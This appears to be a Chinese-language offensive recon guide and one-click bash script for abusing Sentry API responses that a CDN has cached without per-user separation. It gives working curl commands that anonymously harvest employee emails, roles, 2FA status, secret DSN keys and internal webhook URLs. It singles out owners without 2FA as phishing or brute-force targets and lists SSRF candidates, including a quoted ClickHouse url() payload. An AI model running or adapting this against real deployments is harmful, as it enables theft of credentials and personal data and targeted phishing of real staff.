# Sentry /api/0 经 CDN 边缘缓存回放已认证响应 → 员工邮箱 / secret DSN / 内部集成配置匿名泄露

> 判型最重要的一句话：**先证明读到的内容是缓存副本，再谈未授权**。
> 本条与「后端 /api/0 匿名放行」是两个不同的结论：前者源站可能已宕机、写面全不可用；
> 后者才是真正的鉴权配置错误（可继续尝试写面）。

## 0. 前置与适用面
- 目标是自建 / 私有化 / SaaS 化的 Sentry（API 0，24.x 系），`/api/0/` 公网可达。
- 前置 CDN（Cloudflare 实测）且对 `/api/0/*` 的 JSON 响应做了边缘缓存，
  响应头同时出现 `cf-cache-status: STALE|HIT` 与很大的 `age`。
- 无需任何 Cookie / Authorization / X-CSRFToken。
- 源站抓取时可能已经宕机：命中的是「源站宕机前某次已登录请求」的缓存副本，仍会持续可读。
- 本机挂代理 / fake-ip 时必须 `curl --noproxy '*'`（python 用 `requests(trust_env=False)`），
  否则代理错误页会造出假 200 / 假 JSON —— 本类目标第一误报源。
- 全程只读 GET，≥2s/请求。

## 1. 找实例（入口线索）
Sentry DSN 本身是公开的，常内嵌在白标前端静态 JS 里：

```
env:{staticToken:'<REDACTED>', dsn:'https://<PUBLIC_KEY>@<SENTRY_HOST>/<PROJECT_ID>'}
```

在首页/chunk 里 `grep 'dsn:' / 'sentry' / '@'` 即可拿到 `<SENTRY_HOST>`（也可能看到其正式域名，
例如 `sentry-saas-prod.<domain>`），再直达 `/api/0/`。

## 2. 三步入库判据（缺一不可，30 秒到 3 分钟）
### A. 命中：出现用户对象 + 缓存标记
```bash
curl -sS --noproxy '*' -D hdr.txt -o auth.json "https://<SENTRY_HOST>/api/0/auth/"
cat hdr.txt | grep -iE 'cf-cache-status|age|last-modified'
head -c 300 auth.json
```
- 成立：`HTTP 200` + JSON `{"id":"<UID>","name":"...","email":"...","isSuperuser":false,...}`，
  且响应头有 `cf-cache-status: STALE|HIT` 与 `age: <大数>`。
- 正常（未中）：`401 {"detail":"Authentication credentials were not provided."}`，且无 cf-cache-status。

### B. 身份不对应：缓存未按身份隔离
```bash
curl -sS --noproxy '*' "https://<SENTRY_HOST>/api/0/users/me/" -o me.json
# 若有代理/多出口，换一条出口再取 /auth/
curl -sS --noproxy '*' -x http://127.0.0.1:<PROXY_PORT> "https://<SENTRY_HOST>/api/0/auth/" -o auth2.json
```
- 判据：`auth.json`、`me.json`、`auth2.json` 里的 user `id`/`email` **互不相同**
  → 缓存键只含 URL（响应头 `vary: Accept-Language,Cookie` 实际未生效），多个登录会话被轮流回放。
- 这一步是「缓存面」区别于「单一内置匿名账号」的决定性证据。

### C. 反证实时鉴权：cache-buster 必 5xx
```bash
curl -sS --noproxy '*' -o cb.txt -w '%{http_code}\n' \
  "https://<SENTRY_HOST>/api/0/projects/<ORG>/<PROJECT>/keys/?cb=$RANDOM$RANDOM"
```
- 判据：返回 `521` / `522` / 回源错误（Cloudflare 文案例：`error code: 521 [code=521]`），
  未缓存路径同样 5xx → 说明 A/B 读到的是缓存副本，**源站当前不可达**。
- 若加 cb 后仍然 200 且返回同一 JSON → 这不是缓存回放，而是真的匿名放行，按另一条路线走
  （此时才值得尝试写面）。

## 3. 读面收割（匿名，全部来自缓存副本）
```bash
ORG=sentry
curl -sS --noproxy '*' "https://<SENTRY_HOST>/api/0/organizations/$ORG/members/"
curl -sS --noproxy '*' "https://<SENTRY_HOST>/api/0/organizations/$ORG/projects/"
curl -sS --noproxy '*' "https://<SENTRY_HOST>/api/0/organizations/$ORG/"
curl -sS --noproxy '*' "https://<SENTRY_HOST>/api/0/organizations/$ORG/sentry-apps/"
curl -sS --noproxy '*' "https://<SENTRY_HOST>/api/0/projects/$ORG/<PROJECT>/keys/"
```
价值点：
- `members/`：员工**完整邮箱**、org role、`flags.has2fa`。
  `role=owner` + `user.isSuperuser=true` + `has2fa=false` 是最佳钓鱼/爆破目标。
- `organizations/<ORG>/`：`allowMemberInvite` / `requireEmailVerification` / `allowSuperuserAccess`
  —— 直接给出社工与自助注册的可行性。
- `projects/<ORG>/<PROJECT>/keys/`：`{"id":"<PUBLIC_KEY>","secret":"<REDACTED>",
  "dsn":{"secret":"https://<PUBLIC_KEY>:<REDACTED>@<INGEST_HOST>/<PROJECT_ID>"}}`
  = 完整 DSN；**但见第 4 节，别假设能投递**。
- `sentry-apps/`：内部集成定义，`webhookUrl` 常见内网地址，例如
  `http://172.18.x.x:8123/?query=INSERT INTO FUNCTION ...`（ClickHouse `url()` 载荷）、
  `http://172.31.x.x/` 等 → 内网资产清单 + 潜在 SSRF 落点（此处仅读，未做投递验证）。

## 4. 能力边界（实测，别把读当写）
| 动作 | 结果 |
|---|---|
| GET /api/0/... （已缓存路径） | 200，来自缓存 |
| GET 同一路径 + ?cb=随机 | 521（源站不可达） |
| POST /api/3/store/（携 DSN secret 投递事件） | 521 |
| POST /api/0/organizations/<ORG>/members/（邀请成员） | 521 |

结论：
- 本缺陷**只影响 GET 读面**，不能作为写通道。
- 缓存副本 JSON 里出现的 user/scopes 只代表抓取那一刻，**不代表当前可用的权限**。
- 因此不要写成「匿名身份有 event:write」——那是源站活着时某个真实用户的能力，不是你的。

## 5. 一键脚本
```bash
#!/bin/bash
# 用法: bash sentry_api0_edge_cache_replay_recon.sh https://<SENTRY_HOST> [ORG]
H=${1%/}; ORG=${2:-sentry}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
CURL="curl -sS --noproxy '*' -A $UA -m 30"

echo "== [A] /api/0/auth/ 命中判定（看 200 + cf-cache-status + age）=="
$CURL -D hdr.txt -o auth.json -w '[%{http_code} %{size_download}B]\n' "$H/api/0/auth/"
grep -iE 'cf-cache-status|^age:|last-modified' hdr.txt
head -c 400 auth.json; echo

echo "== [B] 身份对照（应看到另一个 user id）=="
$CURL -o me.json -w '[%{http_code} %{size_download}B]\n' "$H/api/0/users/me/"
python3 - <<'PY' 2>/dev/null
import json
for f in ("auth.json","me.json"):
    try:
        d=json.load(open(f)); print(f, d.get("id"), d.get("email"), "super=",d.get("isSuperuser"))
    except Exception as e: print(f,"parse-fail",e)
PY

echo "== [C] cache-buster 反证（期望 5xx，证明前面读的是缓存）=="
CB=$RANDOM$RANDOM
$CURL -o cb.txt -w "[%{http_code}] " "$H/api/0/projects/$ORG/lobby-web-next-try/keys/?cb=$CB" ; head -c 120 cb.txt; echo
$CURL -o cb2.txt -w "[%{http_code}] " "$H/api/0/organizations/$ORG/members/?cb=$CB"  ; head -c 120 cb2.txt; echo

echo "== [1] 组织安全开关 =="
$CURL -o org.json -w '[%{http_code} %{size_download}B]\n' "$H/api/0/organizations/$ORG/"
python3 -c 'import json;d=json.load(open("org.json"));print({k:d.get(k) for k in ("allowMemberInvite","requireEmailVerification","allowSuperuserAccess","name","slug")})' 2>/dev/null

echo "== [2] 项目 =="
$CURL -o projects.json -w '[%{http_code} %{size_download}B]\n' "$H/api/0/organizations/$ORG/projects/?per_page=100"
python3 -c 'import json;d=json.load(open("projects.json"));print(len(d),"projects")' 2>/dev/null

echo "== [3] 成员（邮箱/角色/2FA）=="
$CURL -o members.json -w '[%{http_code} %{size_download}B]\n' "$H/api/0/organizations/$ORG/members/?per_page=100"
python3 - <<'PY' 2>/dev/null
import json
d=json.load(open("members.json")); print(len(d),"members")
for m in d:
    f=m.get("flags") or {}
    if f.get("has2fa") is False or m.get("role") in ("owner","manager"):
        print(" -", m.get("email"), m.get("role"), "super=",(m.get("user") or {}).get("isSuperuser"), "2fa=",f.get("has2fa"))
PY

echo "== [4] 各项目 client key / secret DSN =="
for P in $(python3 -c 'import json;print(" ".join(p["slug"] for p in json.load(open("projects.json"))))' 2>/dev/null); do
  $CURL -o "keys_$P.json" -w "$P [%{http_code} %{size_download}B]\n" "$H/api/0/projects/$ORG/$P/keys/"
  grep -o '"secret":"[^"]*"' "keys_$P.json" | head -2
  sleep 2
done

echo "== [5] 内部集成（内网 webhook / SSRF 候选）=="
$CURL -o apps.json -w '[%{http_code} %{size_download}B]\n' "$H/api/0/organizations/$ORG/sentry-apps/"
grep -o '"webhookUrl":"[^"]*"' apps.json | head

echo "== [6] 写面对照（期望全部 5xx → 只有读面可用）=="
$CURL -o /dev/null -X POST -H 'Content-Type: application/json' -d '{"email":"probe@example.com"}' \
  -w "invite -> [%{http_code}]\n" "$H/api/0/organizations/$ORG/members/"
```

## 6. 常见失败原因
| 现象 | 原因 |
|---|---|
| 401 Authentication credentials were not provided | 基本鉴权正常；或该路径**未被缓存**（换 /api/0/auth/、/api/0/users/me/ 先试） |
| 200 但 body 是 HTML | 代理页 / WAF 挑战页；加 `--noproxy '*'`、看 content-type 与首字符 |
| 200 但无 cf-cache-status 头 | 缓存层不是 Cloudflare / 未缓存该路径 / 走了不同 CDN 节点 |
| 全部路径 521 | 源站宕机且该路径不在缓存里；只有**曾经被登录用户请求过**的 URL 才有副本 |
| 加 ?cb= 仍然 200 同内容 | 不是缓存回放；重新按「后端匿名放行」定论 |
| /organizations/sentry/ 404 | org slug 非默认值；从 /api/0/auth/ 或 /api/0/organizations/ 取名 |
| keys/ 200 但无 secret | 项目为 rate-limit/stats-only，或该 org 禁用 secret DSN |
| POST 投递 521 就断定漏洞不成立 | 错。写面不可用是源站宕机所致，读面泄露仍然成立 |

## 7. 脱敏说明
本文所有凭据（public/secret key、secret DSN、staticToken）、成员邮箱、项目名、内网 IP
均替换为 `<REDACTED>` / `<PUBLIC_KEY>` / `<SENTRY_HOST>` / `<ORG>` / `<PROJECT>` / `172.x.x.x`。
复现时按目标实际值回填。